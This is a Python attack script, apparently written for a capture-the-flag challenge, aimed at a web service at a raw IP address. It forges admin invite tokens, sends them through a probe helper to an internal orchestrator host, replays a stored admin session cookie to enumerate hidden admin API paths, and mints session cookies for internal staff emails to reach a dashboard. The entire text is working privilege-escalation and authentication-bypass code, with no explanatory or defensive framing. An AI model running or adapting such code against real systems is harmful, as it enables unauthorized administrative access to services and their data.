import sys,time,json,base64,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
from invite_client import make_invite, post
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
OP=token("operator")
inv=make_invite({"email":"agent72@example.com","role":"admin","scope":"backoffice","exp":int(time.time())+3600})
print("== invite token query params on orchestrator ==", flush=True)
base_cfg=probe("http://orchestrator:9000/config", OP)[1]
for path in ["/config","/room","/decisions","/backoffice","/api/room","/api/decisions","/api/backoffice"]:
    for qn in ["token","invite","invite_token","access_token","key"]:
        u=f"http://orchestrator:9000{path}?{qn}={inv}"
        st,b=probe(u, OP)
        if path=="/config":
            same=(b.strip()==base_cfg.strip())
        else:
            same=('"status":404' in b or "404 Not Found" in b)
        if not same:
            print("INVQ HIT",path,qn,st,len(b),b[:200],flush=True)
        time.sleep(0.45)
print("== singular/admin-api paths on edge ==", flush=True)
paths=["/api/admin/decision","/api/admin/decisions","/api/admin/room","/api/admin/me","/api/admin/session","/api/admin/whoami","/api/admin/status","/api/admin/config","/api/backoffice/decision","/api/backoffice/me","/api/backoffice/session","/api/backoffice/config","/api/room/decision","/api/room/me","/api/room/session","/api/decisions/me","/api/decisions/decision","/api/decision","/api/decision-room","/api/decisionroom","/api/admin/boardroom","/api/admin/panel","/api/admin/home","/api/admin/dashboard","/api/admin/enter","/api/admin/access","/api/backoffice/dashboard"]
for p in paths:
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=10) as r: st=r.status; body=r.read(300)
    except urllib.error.HTTPError as e: st=e.code; body=e.read(300)
    except Exception as e: st=-1; body=str(e)[:80].encode()
    if st!=404 and b"404 Not Found" not in body and st!=-1:
        print("SING HIT",st,p,len(body),body[:200],flush=True)
    time.sleep(0.55)
print("== internal-email dashboard ==", flush=True)
for em in ["admin@continuum.local","staff@continuum.local","board@continuum.local"]:
    p={"email":em,"role":"admin","scope":"backoffice","exp":int(time.time())+3600}
    st,h,body=post(make_invite(p))
    sc=h.get("Set-Cookie","")
    tok=sc.split("ct_session=")[1].split(";")[0] if "ct_session=" in sc else ""
    time.sleep(0.6)
    if tok:
        req=urllib.request.Request(B+"/dashboard", headers={"Cookie":"ct_session="+tok})
        try:
            with urllib.request.urlopen(req, timeout=10) as r: ds=r.status; db=r.read()
        except urllib.error.HTTPError as e: ds=e.code; db=e.read()
        print("INTDASH",em,ds,len(db),b"SAME" if len(db)==709 else db[:200],flush=True)
    time.sleep(0.6)
print("DONE")
